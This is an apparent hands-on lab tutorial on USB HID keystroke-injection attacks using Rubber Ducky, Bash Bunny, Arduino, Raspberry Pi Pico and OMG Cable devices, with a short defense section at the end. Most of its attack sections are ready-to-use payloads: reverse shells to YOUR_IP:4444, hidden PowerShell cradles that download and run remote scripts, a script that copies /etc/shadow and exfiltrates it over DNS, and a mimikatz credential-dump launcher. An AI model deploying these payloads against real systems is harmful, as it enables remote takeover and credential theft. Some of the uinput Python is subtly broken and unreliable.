# USB HID Attacks — Rubber Ducky & BadUSB — Lab

## Overview

USB HID (Human Interface Device) attacks make your computer think a USB device is a keyboard. It types keystrokes faster than any human — executing commands, downloading payloads, taking over the machine. All against your **own computer**.

---

## 1. How HID Attacks Work

```
USB Device → Computer thinks it's a keyboard → Injects keystrokes → Executes commands
```

No device drivers needed. No malware warnings. The computer trusts its keyboard.

---

## 2. Rubber Ducky Script (DuckyScript)

### Install Duck Toolkit

```bash
git clone https://github.com/kevthehermit/DuckToolkit.git
cd DuckToolkit
sudo python setup.py install
```

### Basic payload — reverse shell

```duckyscript
REM Reverse shell (Linux)
DELAY 1000
GUI r
DELAY 500
STRING terminal
ENTER
DELAY 1000
STRING bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
ENTER
```

### Windows — PowerShell download cradle

```duckyscript
REM Download and execute payload (Windows)
DELAY 2000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -NoLogo -NoProfile -Command "IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/payload.ps1')"
ENTER
```

### Windows — reverse shell

```duckyscript
REM Powercat reverse shell
DELAY 2000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -NoP -NonI -W Hidden -Exec Bypass -C "IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/powercat.ps1');powercat -c YOUR_IP -p 4444 -e cmd"
ENTER
```

### MacOS — reverse shell

```duckyscript
REM MacOS reverse shell
DELAY 1000
GUI SPACE
DELAY 500
STRING terminal
ENTER
DELAY 1000
STRING bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'
ENTER
```

### Compile the script

```bash
# Compile DuckyScript to binary
java -jar duckencoder.jar -i payload.txt -o inject.bin

# Or use DuckToolkit
python DuckToolkit.py -l us -i payload.txt -o inject.bin
```

---

## 3. HID Attack with Arduino/RPi Pico

### Arduino Leonardo/Micro setup

```cpp
// Arduino Leonardo HID - reverse shell
#include <Keyboard.h>

void setup() {
    Keyboard.begin();
    delay(2000);
    
    // Open Run dialog (Windows)
    Keyboard.press(KEY_LEFT_GUI);
    Keyboard.press('r');
    Keyboard.releaseAll();
    delay(500);
    
    // Type PowerShell download cradle
    Keyboard.print("powershell -WindowStyle Hidden -NoP -NonI -Exec Bypass -C \"IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/payload.ps1')\"");
    Keyboard.press(KEY_RETURN);
    Keyboard.releaseAll();
}

void loop() {}
```

### RPi Pico as HID

```python
# CircuitPython on RPi Pico — USB HID keyboard
import usb_hid
from adafruit_hid.keyboard import Keyboard
from adafruit_hid.keyboard_layout_us import KeyboardLayoutUS
from adafruit_hid.keycode import Keycode
import time

keyboard = Keyboard(usb_hid.devices)
layout = KeyboardLayoutUS(keyboard)
time.sleep(2)

# Open Run
keyboard.send(Keycode.GUI, Keycode.R)
time.sleep(0.5)

# Type command
layout.write("powershell -WindowStyle Hidden -NoP -NonI -Exec Bypass -C \"IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/payload.ps1')\"")
keyboard.send(Keycode.ENTER)
```

---

## 4. Bash Bunny — Advanced HID Attack

The Bash Bunny by Hak5 supports multiple attack modes and payload switching.

### Payload — Linux cred harvester

```bash
#!/bin/bash
# payload.txt for Bash Bunny
LED R G 100

# Check if target is Linux
ATTACKMODE HID_STORAGE

# Copy /etc/shadow and /etc/passwd
mount /dev/sda1 /mnt
cp /etc/passwd /mnt/passwd.txt
cp /etc/shadow /mnt/shadow.txt
umount /mnt

# Exfiltrate via DNS
for line in $(cat /mnt/shadow.txt); do
    nslookup $line.mydomain.com
done

LED G 100
```

### Payload — Windows mimikatz dump

```bash
#!/bin/bash
# payload.txt — Dump credentials with mimikatz
LED R G 100

ATTACKMODE HID_STORAGE

# Establish C2
cp /root/payloads/switch1/connect.ps1 /mnt/
cp /root/payloads/switch1/mimikatz.exe /mnt/

# Execute via PowerShell
QUACK GUI r
QUACK DELAY 500
QUACK STRING powershell -Exec Bypass -File D:\\connect.ps1
QUACK ENTER

LED G 100
```

---

## 5. Software USB HID Emulation

If you have admin/root, you can emulate a keyboard without physical hardware:

### Windows (with PowerShell)

```powershell
# Use InputSimulator or SendKeys
Add-Type -AssemblyName System.Windows.Forms
[System.Windows.Forms.SendKeys]::SendWait("powershell -WindowStyle Hidden -NoP -NonI -W Hidden -Exec Bypass -C `"IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/payload.ps1')`"")
Start-Sleep -Seconds 1
[System.Windows.Forms.SendKeys]::SendWait("{ENTER}")
```

### Linux (with uinput)

```bash
# Emulate keyboard via /dev/uinput
sudo apt install -y python3-uinput
```

```python
#!/usr/bin/env python3
import uinput
import time

device = uinput.Device([
    uinput.KEY_LEFTCTRL,
    uinput.KEY_LEFTALT,
    uinput.KEY_T,
    uinput.KEY_ENTER,
])

time.sleep(2)

# Open terminal: Ctrl+Alt+T
device.emit_combo([uinput.KEY_LEFTCTRL, uinput.KEY_LEFTALT, uinput.KEY_T])
time.sleep(1)

# Type command
for char in "bash -c 'bash -i >& /dev/tcp/YOUR_IP/4444 0>&1'":
    uinput.emit_combo([getattr(uinput, f"KEY_{char.upper()}")])
    time.sleep(0.02)

device.emit_combo([uinput.KEY_ENTER])
```

---

## 6. OMG Cable — HID in a Charging Cable

The OMG Cable looks like a normal phone charging cable but contains a hidden HID attack platform.

### Payload deployment

```bash
# Configure via web interface at http://192.168.4.1
# Upload Duckyscript payload
# Cable executes payload when plugged in
# Can also exfiltrate keystrokes to the attacker
```

---

## 7. Full Lab Script

```bash
#!/bin/bash
# USB HID attacks lab

echo "========================================="
echo "USB HID Attacks Lab"
echo "========================================="

# 1. Create a DuckyScript payload
echo ""
echo "[1] Creating DuckyScript payload..."
cat > /tmp/rubber_ducky.txt << 'EOF'
DELAY 2000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -NoP -NonI -W Hidden -Exec Bypass -C "whoami"
ENTER
EOF

echo "  Payload saved: /tmp/rubber_ducky.txt"
cat /tmp/rubber_ducky.txt

# 2. Compile (if Duck Encoder available)
echo ""
echo "[2] Compiling DuckyScript..."
if command -v java &>/dev/null; then
    java -jar duckencoder.jar -i /tmp/rubber_ducky.txt -o /tmp/inject.bin 2>/dev/null && \
      echo "  Compiled: /tmp/inject.bin" || echo "  Download: https://github.com/hak5/usb-rubber-ducky"
fi

# 3. Generate Arduino sketch
echo ""
echo "[3] Arduino Leonardo sketch:"
cat > /tmp/hid_arduino.ino << 'EOF'
#include <Keyboard.h>
void setup() {
  Keyboard.begin();
  delay(2000);
  Keyboard.press(KEY_LEFT_GUI);
  Keyboard.press('r');
  Keyboard.releaseAll();
  delay(500);
  Keyboard.print("powershell -WindowStyle Hidden -NoP -Exec Bypass -C \"whoami\"");
  Keyboard.press(KEY_RETURN);
  Keyboard.releaseAll();
}
void loop() {}
EOF

echo "  Arduino sketch: /tmp/hid_arduino.ino"

# 4. Python uinput test
echo ""
echo "[4] Linux uinput test (requires root):"
echo "  sudo python3 -c \"import uinput; print('uinput available')\""

echo ""
echo "[5] Hardware options:"
echo "  Arduino Leonardo    — $5-10"
echo "  RPi Pico            — $4"
echo "  Rubber Ducky        — $60"
echo "  Bash Bunny          — $120"
echo "  OMG Cable           — $80"

echo ""
echo "[+] Lab complete."
```

---

## HID Attack Comparison

| Device | Price | Speed | Storage | Features |
|---|---|---|---|---|
| Arduino Leonardo | $5-10 | Fast | None | Simple, cheap |
| RPi Pico | $4 | Fast | None | Programmable in Python |
| Rubber Ducky | $60 | Very fast | microSD | Encrypted payloads |
| Bash Bunny | $120 | Fast | Storage | Multi-mode, file exfiltration |
| OMG Cable | $80 | Fast | None | Hidden in charging cable |

---

## Defense Against HID Attacks

| Defense | How it works |
|---|---|
| **Screen lock** | Require password when screen locks — prevents plug-and-pwn |
| **USB device whitelisting** | Only allow known USB devices |
| **Disable USB ports** | Physically disable unused ports |
| **USBGuard** (Linux) | Block/allow USB devices by policy |
| **Group Policy** (Windows) | Block HID devices except keyboard/mouse |
| **Physical security** | Locked cases, secure server rooms |
| **End-user training** | Don't plug in unknown USB devices |

---

## Security Notes

- **A USB device can be any HID device** — that "charging cable" is typing at 1000 WPM
- **HID attacks bypass all software security** — you can't patch against a keyboard
- **Lock your screen** before walking away — it's the only defense that works everywhere
- After this lab: disable autorun, enable USBGuard, and never plug unknown USB devices into your machine
